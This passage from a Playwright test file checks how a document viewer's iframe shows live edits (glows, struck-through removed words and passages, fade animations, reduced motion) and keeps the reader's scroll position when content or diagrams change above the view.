    ['A claim.\n\nNext.\n\n[^1]: Why.\n', 'A claim.[^1]\n\nNext.\n\n[^1]: Why.\n', 'P: A claim.1'],
    // An image no viewer drew shows its alt text in its place.
    ['See ![x](a.png)\n\nNext.\n', 'See ![x](b.png)\n\nNext.\n', 'P: See x'],
    ['| a | b |\n| - | - |\n| ![x](a.png) | c |\n', '| a | b |\n| - | - |\n| ![x](b.png) | c |\n', 'TR: x\nc'],
  ]) {
    await show(page, before);
    // Drawn before the new version replaces it, as one sent while the frame loads is shown alone, with no glow.
    await frame(page);
    await expect(f.locator('.shit-flash')).toHaveCount(0);
    await page.evaluate(([s, w]) => window.docFrame.version(s, w), [source, liveChanges(before, source).glows] as const);
    await expect.poll(glowing).toContain(block);
    expect(await glowing()).not.toContain('P: Next.');
  }

  const source = 'See ![x](b.png)\n\nNext.\n';
  await show(page, source);
  await expect(f.locator('p').first()).toHaveText('See x');
  const start = source.indexOf('!');
  await page.evaluate((r) => window.docFrame.sides([r], []), { start, end: source.indexOf('\n') });
  await expect.poll(async () => (await page.evaluate(() => window.docFrame.reported())).sides.length).toBe(1);
  const [{ boxes }] = await page.evaluate(() => window.docFrame.reported().sides);
  const paragraph = await f.locator('p').first().evaluate((p) => p.getBoundingClientRect().toJSON() as DOMRect);
  const next = await f.locator('p').last().evaluate((p) => p.getBoundingClientRect().top);
  expect(boxes[0]!.top).toBeLessThanOrEqual(paragraph.top + 1);
  expect(boxes[0]!.top + boxes[0]!.height).toBeLessThan(next);
});

test.describe('the passages a live version removed', () => {
  const before = '# Doc\n\nFirst.\n\nGone.\n\nLast.\n';
  const source = '# Doc, renamed\n\nFirst.\n\nLast.\n';
  const last = source.indexOf('Last.');
  const thread = { id: 't1', seed: '1', kind: 'thread' as const, start: last, end: last + 5 };
  const ranges = [{ start: 0, end: source.indexOf('\n') + 1 }];
  const removed = [{ id: 'change-1', start: last, end: last, removed: 'Gone.\n\n' }];

  // The frame showing before, each animation it starts from now on held at its start and counted, so
  // the test runs them rather than the clock.
  async function held(page: Page, view: 'rendered' | 'source' = 'rendered'): Promise<Frame> {
    await loadBundle(page, code);
    await show(page, before, [thread], [], view);
    const f = await frame(page);
    await f.evaluate(() => {
      const animate = Element.prototype.animate;
      const counted = globalThis as { animated?: number };
      counted.animated = 0;
      Element.prototype.animate = function (this: Element, ...args: Parameters<Element['animate']>) {
        counted.animated!++;
        const a = animate.apply(this, args);
        a.pause();
        return a;
      };
    });
    return f;
  }

  const arrives = (page: Page, view: 'rendered' | 'source' = 'rendered') =>
    page.evaluate(([s, h, v, r, rm]) => window.docFrame.show(s, [h], [], v, undefined, r, rm), [source, thread, view, ranges, removed] as const);

  // The doc's blocks or source rows, removed ones struck through or not, and what else Show changes
  // shows; the glows held at their start, as they run on the clock.
  const shown = (f: Frame) =>
    f.evaluate(() => {
      const glowing = [...document.querySelectorAll('.shit-flash')].map((e) => {
        for (const a of e.getAnimations()) {
          a.pause();
          a.currentTime = 0;
        }
        return e.textContent!.trim();
      });
      const blocks = [...document.getElementById('doc')!.children].map((e) =>
        e.classList.contains('shit-removed') ? `removed: ${e.textContent!.trim()} (${getComputedStyle(e).textDecorationLine})` : e.textContent!.trim(),
      );
      const marks = document.querySelectorAll('.shit-mark').length;
      return { blocks, glowing, marks, changes: document.body.classList.contains('changes'), added: CSS.highlights.get('shit-added')?.size ?? 0 };
    });
  const settled = { glowing: [], marks: 0, changes: false, added: 0 };

  // Ends what the removed passages are doing: showing a moment, or closing.
  const step = (f: Frame) =>
    f.evaluate(() => {
      for (const e of document.querySelectorAll('.shit-removed')) for (const a of e.getAnimations()) a.finish();
    });
  // Holds the closing removed passages at time t, and returns how many there are.
  const closingAt = (f: Frame, t: number) =>
    f.evaluate((t) => {
      const animations = [...document.querySelectorAll('.shit-removed')].flatMap((e) => e.getAnimations());
      for (const a of animations) a.currentTime = t;
      return animations.length;
    }, t);
  const animated = (f: Frame) => f.evaluate(() => (globalThis as { animated?: number }).animated);
  const frameHeight = (page: Page) => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().height);
  const threadTop = async (page: Page) => (await reported(page)).positions.at(-1)?.find((p) => p.id === 't1')?.rects[0]?.top;

  test('show struck through, alone, where Show changes shows them, then close with the frame and threads following', async ({ page }) => {
    const f = await held(page);
    await arrives(page);
    await expect
      .poll(() => shown(f))
      .toEqual({ ...settled, blocks: ['Doc, renamed', 'First.', 'removed: Gone. (line-through)', 'Last.'], glowing: ['Doc, renamed'] });
    await expect.poll(() => threadTop(page)).toBeGreaterThan(0);
    const open = { height: await frameHeight(page), top: (await threadTop(page))! };

    await step(f);
    await expect.poll(() => closingAt(f, 250)).toBe(1);
    await expect.poll(() => frameHeight(page)).toBeLessThan(open.height);
    await expect.poll(async () => (await threadTop(page))!).toBeLessThan(open.top);
    const halfway = { height: await frameHeight(page), top: (await threadTop(page))! };
    expect((await shown(f)).blocks).toContain('removed: Gone. (line-through)');

    await step(f);
    await expect.poll(async () => (await shown(f)).blocks).toEqual(['Doc, renamed', 'First.', 'Last.']);
    await expect.poll(() => frameHeight(page)).toBeLessThan(halfway.height);
    await expect.poll(async () => (await threadTop(page))!).toBeLessThan(halfway.top);
    expect(await f.evaluate(() => document.querySelectorAll('#doc [style]').length)).toBe(0);
  });

  test('in the source view, show as rows where Show changes shows them, then close', async ({ page }) => {
    const f = await held(page, 'source');
    await arrives(page, 'source');
    await expect
      .poll(() => shown(f))
      .toEqual({ ...settled, blocks: ['# Doc, renamed', '', 'First.', '', 'removed: Gone. (line-through)', 'Last.'], glowing: ['# Doc, renamed'] });
    await step(f);
    await expect.poll(() => closingAt(f, 0)).toBe(1);
    await step(f);
    await expect.poll(async () => (await shown(f)).blocks).toEqual(['# Doc, renamed', '', 'First.', '', 'Last.']);
  });

  test('with reduced motion, show for the same moment, then go at once', async ({ page }) => {
    await page.emulateMedia({ reducedMotion: 'reduce' });
    const f = await held(page);
    await arrives(page);
    await expect.poll(async () => (await shown(f)).blocks).toContain('removed: Gone. (line-through)');
    expect(await animated(f)).toBe(1);
    await step(f);
    await expect.poll(async () => (await shown(f)).blocks).toEqual(['Doc, renamed', 'First.', 'Last.']);
    expect(await animated(f)).toBe(1);
  });

  test('a newer version ends them, and shows as it is', async ({ page }) => {
    const f = await held(page);
    await arrives(page);
    await expect.poll(async () => (await shown(f)).blocks).toContain('removed: Gone. (line-through)');
    await f.evaluate(() => ((globalThis as { held?: Animation[] }).held = document.querySelector('.shit-removed')!.getAnimations()));
    await show(page, '# Doc, renamed\n\nFirst, again.\n\nLast.\n');
    await expect.poll(async () => (await shown(f)).blocks).toEqual(['Doc, renamed', 'First, again.', 'Last.']);
    // The moment it was showing for, run out, closes nothing.
    await f.evaluate(() => (globalThis as { held?: Animation[] }).held!.forEach((a) => a.finish()));
    expect((await shown(f)).blocks).toEqual(['Doc, renamed', 'First, again.', 'Last.']);
    expect(await animated(f)).toBe(1);
  });
});

test.describe('the words a live version removed from blocks that stay', () => {
  const long = 'and then a good deal more of it that fills lines '.repeat(6).trim();
  const older = [
    '## Plan for the big release',
    `We will **very carefully** ship it ${long} after the \`final\` review.`,
    '- first item with extra words\n- second',
    '> quoted words to drop',
    '| a | b |\n| - | - |\n| one two | 3 |',
    '```\nkeep();\ndrop();\nend();\n```',
    'Tail **ends** right here.\n',
  ].join('\n\n');
  const newer = older
    .replace(' right', '')
    .replace(' big', '')
    .replace(' **very carefully**', '')
    .replace(` ${long}`, '')
    .replace(' `final`', '')
    .replace(' with extra words', '')
    .replace(' words to', '')
    .replace(' two', '')
    .replace('drop();\n', '');

  // Each animation the frame starts from now on held at its start and counted, for the test to run.
  const hold = (f: Frame) =>
    f.evaluate(() => {
      const animate = Element.prototype.animate;
      const counted = globalThis as { animated?: number };
      counted.animated = 0;
      Element.prototype.animate = function (this: Element, ...args: Parameters<Element['animate']>) {
        counted.animated!++;
        const a = animate.apply(this, args);
        a.pause();
        return a;
      };
    });
  const step = (f: Frame) => f.evaluate(() => document.getAnimations().forEach((a) => a.finish()));
  const animated = (f: Frame) => f.evaluate(() => (globalThis as { animated?: number }).animated);

  // newer, as a version of older that arrived live.
  async function arrives(page: Page, older: string, newer: string): Promise<void> {
    const { glows, removals } = liveChanges(older, newer);
    const struck = removals.flatMap((r) => r.struck ?? []);
    await page.evaluate(([s, w, st]) => window.docFrame.version(s, w, [], [], st), [newer, glows, struck] as const);
  }

  async function shownFrame(page: Page, source: string, view: 'rendered' | 'source' = 'rendered'): Promise<Frame> {
    await loadBundle(page, code);
    await show(page, source, [], [], view);
    const f = await frame(page);
    await hold(f);
    return f;
  }

  const texts = (f: Frame, blocks: string) => f.evaluate((s) => [...document.querySelectorAll(s)].map((e) => e.textContent!.trim()), blocks);
  const struck = (f: Frame) => f.evaluate(() => [...document.querySelectorAll('.shit-struck')].map((e) => e.textContent));
  const frameHeight = (page: Page) => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().height);
  const BLOCKS = '#doc h2, #doc p, #doc li, #doc td, #doc pre';

  test('show struck where they were, as they read, then fade, and their blocks ease to their height without them', async ({ page }) => {
    const f = await shownFrame(page, newer);
    const settled = { blocks: await texts(f, BLOCKS), height: await frameHeight(page) };
    await show(page, older);
    await expect(page.frameLocator('iframe.doc-frame').locator('#doc h2')).toHaveText('Plan for the big release');
    const was = await texts(f, BLOCKS);

    await arrives(page, older, newer);
    await expect.poll(() => struck(f)).toEqual([' big', ' very carefully', ` ${long}`, ' final', ' with extra words', ' words to', ' two', '\ndrop();', ' right']);
    expect(await texts(f, BLOCKS)).toEqual(was);
    const look = await f.evaluate(() => ({
      line: getComputedStyle(document.querySelector('.shit-struck')!).textDecorationLine,
      strong: document.querySelector('.shit-struck strong')?.textContent,
      code: document.querySelector('p .shit-struck code')?.textContent,
      // Outside the markup before it, whose look it didn't have.
      inMarkup: [...document.querySelectorAll('.shit-struck')].filter((e) => e.closest('strong')).length,
    }));
    expect(look).toEqual({ line: 'line-through', strong: 'very carefully', code: 'final', inMarkup: 0 });
    const height = () => frameHeight(page);
    await expect.poll(height).toBeGreaterThan(settled.height + 20);
    const open = await height();

    // The moment they show for, then the fade.
    await step(f);
    await expect.poll(() => f.evaluate(() => document.getAnimations().filter((a) => (a.effect as KeyframeEffect).getKeyframes().some((k) => k.opacity === '0')).length)).toBeGreaterThan(0);
    expect(await height()).toBeCloseTo(open, -1);
    await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    await f.evaluate(() => document.getAnimations().forEach((a) => (a.currentTime = 250)));
    await expect.poll(height).toBeLessThan(open - 10);
    expect(await height()).toBeGreaterThan(settled.height + 10);
    await step(f);
    await expect.poll(async () => Math.abs((await height()) - settled.height)).toBeLessThanOrEqual(1);
    expect(await texts(f, BLOCKS)).toEqual(settled.blocks);
    expect(await f.evaluate(() => document.querySelectorAll('#doc [style], .shit-easing, .has-struck').length)).toBe(0);
  });

  test('in a list item with a sublist, what follows them moves with the ease, not before it', async ({ page }) => {
    const before = `- parent item ${long}\n  - first child ${long}\n  - last child\n\nAfter the list.\n`;
    const after = before.replaceAll(` ${long}`, '');
    const f = await shownFrame(page, after);
    const tops = () => f.evaluate(() => ['#doc li li:last-child', '#doc > p'].map((s) => document.querySelector(s)!.getBoundingClientRect().top));
    const settled = await tops();
    await show(page, before);
    await expect(page.frameLocator('iframe.doc-frame').locator('#doc')).toContainText(long);
    const was = await tops();

    await arrives(page, before, after);
    await expect.poll(async () => (await struck(f)).length).toBe(2);
    await step(f);
    await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    for (const [t, at] of [
      [0, was],
      [499.9, settled],
    ] as const) {
      await f.evaluate((t) => document.getAnimations().forEach((a) => (a.currentTime = t)), t);
      (await tops()).forEach((top, i) => expect(Math.abs(top - at[i])).toBeLessThanOrEqual(1));
    }
    await step(f);
    await expect.poll(tops).toEqual(settled);
  });

  test('in a list item with text after a code block, don’t draw the block over that text', async ({ page }) => {
    const before = `- item ${long}\n  \`\`\`\n  code();\n  \`\`\`\n  trailing words\n`;
    const f = await shownFrame(page, before);
    await arrives(page, before, before.replace(` ${long}`, ''));
    await expect.poll(async () => (await struck(f)).length).toBe(1);
    await step(f);
    await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    expect(await f.evaluate(() => document.querySelector('#doc pre')!.getAnimations().length)).toBe(0);
  });

  test('from a heading left with none, show in it', async ({ page }) => {
    const before = 'Before.\n\n## Gone words\n\nAfter it.\n';
    const f = await shownFrame(page, before);
    await arrives(page, before, before.replace(' Gone words', ''));
    await expect.poll(async () => (await struck(f)).length).toBe(1);
    expect(await texts(f, '#doc h2 .shit-struck')).toEqual(['Gone words']);
  });

  test('in the source view, show in their rows, beside the line’s number, then go', async ({ page }) => {
    const f = await shownFrame(page, newer, 'source');
    const settled = { rows: await texts(f, '.source-line'), height: await frameHeight(page) };
    await show(page, older, [], [], 'source');
    await expect(page.frameLocator('iframe.doc-frame').locator('.source-line').first()).toContainText('big');

    await arrives(page, older, newer);
    await expect.poll(() => struck(f)).toEqual([' big', ' very carefully', ` ${long}`, ' final', ' with extra words', ' words to', ' two', '\ndrop();', ' right']);
    // The words alone: the source shows no marks of theirs.
    expect(await f.evaluate(() => document.querySelectorAll('.shit-struck *').length)).toBe(0);
    expect((await texts(f, '.source-line'))[0]).toBe('## Plan for the big release');
    // A removed code line is under the line before it, in its row.
    expect(await texts(f, '.source-line')).toContain('keep();\ndrop();');
    // The struck word is on the heading's line, right of its text's start, the number's gutter apart.
    const left = await f.evaluate(() => {
      const row = document.querySelector('.source-line')!;
      const run = row.querySelector('.shit-struck')!.getBoundingClientRect();
      const text = document.createRange();
      text.setStart(row.firstChild!, 0);
      text.setEnd(row.firstChild!, 1);
      const first = text.getBoundingClientRect();
      return { text: first.left - row.getBoundingClientRect().left, level: Math.abs(run.top - first.top), right: run.left > first.left };
    });
    expect(left).toEqual({ text: expect.any(Number), level: expect.any(Number), right: true });
    expect(left.text).toBeGreaterThan(10);
    expect(left.level).toBeLessThan(2);

    await step(f);
    await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    await step(f);
    await expect.poll(async () => Math.abs((await frameHeight(page)) - settled.height)).toBeLessThanOrEqual(1);
    expect(await texts(f, '.source-line')).toEqual(settled.rows);
  });

  test('with reduced motion, show for the same moment, then go at once', async ({ page }) => {
    await page.emulateMedia({ reducedMotion: 'reduce' });
    const f = await shownFrame(page, older);
    await arrives(page, older, newer);
    await expect.poll(async () => (await struck(f)).length).toBe(9);
    // A moment per block with words removed.
    expect(await animated(f)).toBe(7);
    await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    expect(await animated(f)).toBe(7);
  });

  test('a newer version ends them, and shows as it is', async ({ page }) => {
    const f = await shownFrame(page, older);
    await arrives(page, older, newer);
    await expect.poll(async () => (await struck(f)).length).toBe(9);
    await show(page, 'Another.\n');
    await expect.poll(() => texts(f, '#doc > *')).toEqual(['Another.']);
    await step(f);
    expect(await texts(f, '#doc > *')).toEqual(['Another.']);
  });

  test('leave highlights and selections on the text they’re on, while they show and after', async ({ page }) => {
    const before = 'Keep this, drop these few words, then keep the *rest* of it.\n';
    const after = before.replace(', drop these few words', '');
    const at = (text: string) => ({ start: after.indexOf(text), end: after.indexOf(text) + text.length });
    // Over the point the words were at.
    const thread = { id: 't1', seed: '1', kind: 'thread' as const, ...at('this, then') };
    await loadBundle(page, code);
    // The thread's place in the newer version, which the version is drawn with.
    await show(page, before, [thread]);
    const f = await frame(page);
    await hold(f);
    await arrives(page, before, after);
    await expect.poll(async () => (await struck(f)).length).toBe(1);

    const quoted = () => f.evaluate(() => [...CSS.highlights.get('shit-thread')!].map((r) => r.toString()));
    // No stroke is over the struck words.
    const overStruck = () =>
      f.evaluate(() => {
        const run = document.querySelector('.shit-struck');
        const boxes = run ? [...run.getClientRects()] : [];
        return [...document.querySelectorAll('.strokes .marker.thread')].filter((s) => {
          const r = s.getBoundingClientRect();
          return boxes.some((b) => Math.min(r.right, b.right) - Math.max(r.left, b.left) > 8 && Math.min(r.bottom, b.bottom) - Math.max(r.top, b.top) > 8);
        }).length;
      });
    const selects = async (text: string) => {
      await f.evaluate((t) => {
        const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
        for (let n = walker.nextNode() as Text | null; n; n = walker.nextNode() as Text | null) {
          const i = n.data.indexOf(t);
          if (i >= 0) return document.getSelection()!.setBaseAndExtent(n, i, n, i + t.length);
        }
      }, text);
      await expect.poll(async () => (await reported(page)).selections.at(-1)).toMatchObject(at(text));
    };
    await expect.poll(quoted).toEqual(['this, drop these few words, then']);
    expect(await overStruck()).toBe(0);
    await selects('then keep');
    await selects('rest');

    for (let i = 0; i < 3; i++) await step(f);
    await expect.poll(() => struck(f)).toEqual([]);
    await expect.poll(quoted).toEqual(['this, then']);
    await selects('this');
    await selects('keep the');
  });
});

test.describe('the words a live version removed, and the owner’s place', () => {
  const paragraph = (n: number) => `Paragraph ${n}: ${'words that fill a few lines of the doc '.repeat(4).trim()}`;
  const body = `${Array.from({ length: 60 }, (_, i) => paragraph(i + 1)).join('\n\n')}\n`;
  const added = ` ${'and a great deal more that the agent takes out '.repeat(8).trim()}`;
  const lines = Array.from({ length: 60 }, (_, i) => `line${i + 1}();`);
  const fenced = `# Doc\n\nBefore.\n\n\`\`\`\n${lines.join('\n')}\n\`\`\`\n\n${body}`;

  const hold = (f: Frame) =>
    f.evaluate(() => {
      const animate = Element.prototype.animate;
      Element.prototype.animate = function (this: Element, ...args: Parameters<Element['animate']>) {
        const a = animate.apply(this, args);
        a.pause();
        return a;
      };
    });
  const step = (f: Frame) => f.evaluate(() => document.getAnimations().forEach((a) => a.finish()));
  const frameTop = (page: Page) => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
  const struck = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.shit-struck');

  // Where the text starting a text node, or a line of one, is drawn in the window.
  async function onScreen(page: Page, f: Frame, text: string): Promise<number> {
    const top = await f.evaluate((t) => {
      const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
      for (let n = walker.nextNode() as Text | null; n; n = walker.nextNode() as Text | null) {
        const i = n.data.indexOf(t);
        if (i < 0) continue;
        const r = document.createRange();
        r.setStart(n, i);
        r.setEnd(n, i + t.length);
        return r.getClientRects()[0].top;
      }
      return NaN;
    }, text);
    return (await frameTop(page)) + top;
  }

  async function arrives(page: Page, older: string, newer: string): Promise<void> {
    const { glows, removals } = liveChanges(older, newer);
    const stuck = removals.flatMap((r) => r.struck ?? []);
    await page.evaluate(([s, w, st]) => window.docFrame.version(s, w, [], [], st), [newer, glows, stuck] as const);
  }

  async function viewTaken(page: Page, f: Frame) {
    await expect.poll(async () => Math.abs((await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop!)) + (await frameTop(page)))).toBeLessThan(1);
  }

  // Shows doc and scrolls the page so the window's top cuts the line of the text given.
  async function readFrom(page: Page, doc: string, text: string): Promise<Frame> {
    await loadBundle(page, code);
    await show(page, doc);
    const f = await frame(page);
    await hold(f);
    await f.evaluate(() => addEventListener('message', (e) => e.data?.kind === 'view' && ((globalThis as { viewTop?: number }).viewTop = e.data.top)));
    const y = await onScreen(page, f, text);
    await page.evaluate((y) => window.scrollBy(0, y + 5), y);
    await viewTaken(page, f);
    return f;
  }

  // Runs the struck text to its end, halfway through easing on the way, checking at each stage that what
  // moved measures stays put.
  async function leaveKeeping(page: Page, f: Frame, moved: () => Promise<number>): Promise<void> {
    const still = async () => {
      await expect.poll(moved).toBeLessThanOrEqual(2);
      await viewTaken(page, f);
      expect(await moved()).toBeLessThanOrEqual(2);
    };
    await still();
    await step(f);
    await step(f);
    await expect(struck(page)).toHaveCount(0);
    for (const t of [0, 250, 450]) {
      await f.evaluate((t) => document.getAnimations().forEach((a) => (a.currentTime = t)), t);
      await still();
    }
    await step(f);
    await still();
  }

  const movedFromHere = async (page: Page, f: Frame, text: string) => {
    const was = await onScreen(page, f, text);
    return async () => Math.abs((await onScreen(page, f, text)) - was);
  };

  test('removed out of the view, they go at once', async ({ page }) => {
    const older = body.replace(paragraph(3), paragraph(3) + added).replace(paragraph(55), paragraph(55) + added);
    const f = await readFrom(page, older, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 30:');

    await arrives(page, older, body);
    await expect(page.frameLocator('iframe.doc-frame').locator('#doc')).not.toContainText('a great deal more');
    await expect.poll(moved).toBeLessThanOrEqual(2);
    await expect(struck(page)).toHaveCount(0);
  });

  test('in a paragraph across the view’s top, they leave what follows it where it is', async ({ page }) => {
    const older = body.replace('Paragraph 30: ', `Paragraph 30: ${added.trim()} `);
    const f = await readFrom(page, older, 'Paragraph 30:');
    const moved = await movedFromHere(page, f, 'Paragraph 31:');

    await arrives(page, older, body);
    await expect(struck(page)).toHaveCount(1);
    const above = await onScreen(page, f, 'Paragraph 29:');
    await leaveKeeping(page, f, moved);
    expect(await onScreen(page, f, 'Paragraph 29:')).toBeGreaterThan(above + 10);
  });

  test('read while they show, at the view’s top, leave the text after them where it is', async ({ page }) => {
    // Long enough to fill the lines scrolled to on the desktop's width too.
    const older = body.replace('Paragraph 30: ', `Paragraph 30: ${added.trim()}${added} Kept, `);
    const newer = body.replace('Paragraph 30: ', 'Paragraph 30: Kept, ');
    const f = await readFrom(page, older, 'Paragraph 30:');

    await arrives(page, older, newer);
    await expect(struck(page)).toHaveCount(1);
    // The owner scrolls on, to a line that's struck all the way.
    const line = await f.evaluate(() => parseFloat(getComputedStyle(document.querySelector('#doc p')!).lineHeight));
    await page.evaluate((y) => window.scrollBy(0, y), line * 2);
    await viewTaken(page, f);
    await leaveKeeping(page, f, await movedFromHere(page, f, 'Kept,'));
  });

  test('removed from a code block across the view’s top, they leave the lines after them where they are', async ({ page }) => {
    const older = fenced.replace('line30();', 'line30();\ngone1();\ngone2();\ngone3();');
    const f = await readFrom(page, older, 'gone1();');
    // A line after them in the block, and what follows the block.
    const line = await movedFromHere(page, f, 'line31();');
    const following = await movedFromHere(page, f, 'Paragraph 1:');
    const moved = async () => Math.max(await line(), await following());

    await arrives(page, older, fenced);
    await expect(struck(page)).toHaveCount(1);
    const above = await onScreen(page, f, 'line30();');
    await leaveKeeping(page, f, moved);
    expect(await onScreen(page, f, 'line30();')).toBeGreaterThan(above + 10);
  });
});

// The frame keeps the owner's place across the doc's own re-layouts.
test.describe('the owner’s place', () => {
  const paragraphs = Array.from({ length: 60 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`);
  const body = `${paragraphs.join('\n\n')}\n`;
  const withDiagram = `# Doc\n\n\`\`\`mermaid\ngraph TD\n  A-->B\n  B-->C\n  C-->D\n  D-->E\n\`\`\`\n\n${body}`;

  // Holds Mermaid's code until release, so a diagram draws once the test has scrolled; asked counts the
  // loads held.
  async function holdMermaid(page: Page) {
    let release!: () => void;
    const held = new Promise<void>((resolve) => (release = resolve));
    const loads = { asked: 0 };
    await page.route(/\/mermaid\.core-[^/]*\.js$/, async (route) => {
      loads.asked++;
      await held;
      await route.continue();
    });
    return { release, loads };
  }

  const frameTop = (page: Page) => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
  const frameHeight = (page: Page) => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().height);
  const scrollY = (page: Page) => page.evaluate(() => window.scrollY);

  // The doc's paragraphs, or the source view's lines that hold them.
  const PARAGRAPHS = '#doc > p:not(.shit-removed), #doc > .source-line';

  // Where the paragraph starting with text is drawn in the window.
  async function onScreen(page: Page, f: Frame, text: string): Promise<number> {
    const top = await f.evaluate(
      ([t, s]) => [...document.querySelectorAll(s)].find((p) => p.textContent!.startsWith(t))!.getBoundingClientRect().top,
      [text, PARAGRAPHS] as const,
    );
    return (await frameTop(page)) + top;
  }

  // The paragraph at the window's top, by its first words.
  const atTop = (page: Page, f: Frame) =>
    frameTop(page).then((top) =>
      f.evaluate(
        ([y, s]) => [...document.querySelectorAll(s)].find((p) => p.textContent!.startsWith('Paragraph') && p.getBoundingClientRect().bottom > y)!.textContent!.slice(0, 14),
        [-top, PARAGRAPHS] as const,
      ),
    );

  // Scrolls the page so the window's top cuts the first line of the paragraph starting with text, and
  // waits for the frame to get that view.
  async function readFrom(page: Page, f: Frame, text: string): Promise<void> {
    await f.evaluate(() => {
      const w = globalThis as { viewTop?: number };
      if (w.viewTop === undefined) addEventListener('message', (e) => e.data?.kind === 'view' && (w.viewTop = e.data.top));
      w.viewTop = NaN;
    });
    const y = await onScreen(page, f, text);
    await page.evaluate((y) => window.scrollBy(0, y + 5), y);
    await expect.poll(async () => (await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) === -(await frameTop(page))).toBe(true);
  }

  test('a diagram drawn above the view after the render doesn’t move the first line of the view', async ({ page }) => {
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram);
    const f = await frame(page);
    await readFrom(page, f, 'Paragraph 30:');
    const before = { line: await onScreen(page, f, 'Paragraph 30:'), scrolled: await scrollY(page), height: await frameHeight(page) };

    mermaid.release();
    await firstDrawn(page);
    expect(mermaid.loads.asked).toBe(1);
    await expect(page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg')).toBeVisible();
    await expect.poll(() => frameHeight(page)).not.toBe(before.height);
    await expect.poll(async () => Math.abs((await onScreen(page, f, 'Paragraph 30:')) - before.line)).toBeLessThanOrEqual(2);
    expect(await scrollY(page)).not.toBe(before.scrolled);
  });

  test('at the doc’s top, a diagram drawn late moves the doc below it as before', async ({ page }) => {
    const mermaid = await holdMermaid(page);
    await loadBundle(page, code);
    await show(page, withDiagram);
    const f = await frame(page);
    const before = { line: await onScreen(page, f, 'Paragraph 1:'), height: await frameHeight(page) };

    mermaid.release();
    await firstDrawn(page);
    await expect.poll(() => frameHeight(page)).not.toBe(before.height);
    expect(await scrollY(page)).toBe(0);
    expect(Math.abs((await onScreen(page, f, 'Paragraph 1:')) - before.line)).toBeGreaterThan(2);
  });

  // Each animation the frame starts from now on held at its start, for the test to run.
  const holdAnimations = (f: Frame) =>
    f.evaluate(() => {
      const animate = Element.prototype.animate;
      Element.prototype.animate = function (this: Element, ...args: Parameters<Element['animate']>) {
        const a = animate.apply(this, args);
        a.pause();
        return a;
      };
    });
  const removedPassages = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.shit-removed');
  // Ends what the passages leaving are doing: showing a moment, or closing.
  const stepLeaving = (f: Frame) => f.evaluate(() => document.querySelectorAll('.shit-removed').forEach((e) => e.getAnimations().forEach((a) => a.finish())));

  // The body without the paragraphs numbered.
  const without = (...ns: number[]) => `${paragraphs.filter((_, i) => !ns.includes(i + 1)).join('\n\n')}\n`;

  // newer, as a new version of older: as one arriving live does, glowing what it changed and leaving what it
  // removed, as History.tsx's useFlash tells them apart; or as one replayed after a reconnect, which does
  // neither.
  async function arrives(page: Page, older: string, newer: string, live = true): Promise<void> {
    const { glows, removals } = liveChanges(older, newer);
    const removed = removals.filter((r) => !r.inline).map((r, i) => ({ id: `change-${i}`, start: r.at, end: r.at, removed: r.text }));
    await page.evaluate(([s, w, rm]) => window.docFrame.version(s, w, rm), [newer, live ? glows : undefined, live ? removed : undefined] as const);
    const drawn = page.frameLocator('iframe.doc-frame').locator('#doc > :not(.shit-removed)');
    await expect(drawn).toHaveCount(newer.trim().split('\n\n').length);
    await expect(drawn.last()).toHaveText(newer.trim().split('\n\n').at(-1)!.trim());
  }

  for (const live of [true, false]) {
    test(`a version ${live ? 'arriving live' : 'replayed after a reconnect'} that adds lines above the view, or removes them, leaves its first line where it was`, async ({ page }) => {
      await loadBundle(page, code);
      await show(page, body);
      const f = await frame(page);
      await holdAnimations(f);
      await readFrom(page, f, 'Paragraph 30:');
      const before = { line: await onScreen(page, f, 'Paragraph 30:'), scrolled: await scrollY(page) };
      const kept = async () => Math.abs((await onScreen(page, f, 'Paragraph 30:')) - before.line);

      const added = body.replace('Paragraph 3:', `Added: ${'a paragraph the agent added, a few lines long '.repeat(6)}\n\nParagraph 3:`);
      await arrives(page, body, added, live);
      await expect.poll(kept).toBeLessThanOrEqual(2);
      const scrolled = await scrollY(page);
      expect(scrolled).toBeGreaterThan(before.scrolled);

      // A passage removed above the view, and one below it, go at once.
      const removed = added.replace(`${paragraphs[4]}\n\n`, '').replace(`${paragraphs[57]}\n\n`, '');
      await arrives(page, added, removed, live);
      await expect.poll(kept).toBeLessThanOrEqual(2);
      expect(await scrollY(page)).toBeLessThan(scrolled);
      expect(await removedPassages(page).count()).toBe(0);
    });
  }

  test('a version keeps a short line at the view’s top, whose end is where the next block starts', async ({ page }) => {
    const withHeading = body.replace('Paragraph 30:', '## Short\n\nParagraph 30:');
    await loadBundle(page, code);
    await show(page, withHeading);
    const f = await frame(page);
    const heading = async () => (await frameTop(page)) + (await f.evaluate(() => document.querySelector('h2')!.getBoundingClientRect().top));
    await readFrom(page, f, 'Paragraph 29:');
    await page.evaluate(async (y) => window.scrollBy(0, y + 5), await heading());
    await expect.poll(async () => (await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) === -(await frameTop(page))).toBe(true);
    const before = await heading();

    await arrives(page, withHeading, withHeading.replace('Paragraph 3:', `Added: ${'a paragraph the agent added '.repeat(8)}\n\nParagraph 3:`), false);
    await expect.poll(async () => Math.abs((await heading()) - before)).toBeLessThanOrEqual(2);
  });

  // How far the paragraph starting with text is from where it's drawn now, each time it's asked.
  async function movedFromHere(page: Page, f: Frame, text: string): Promise<() => Promise<number>> {
    const line = await onScreen(page, f, text);
    return async () => Math.abs((await onScreen(page, f, text)) - line);
  }

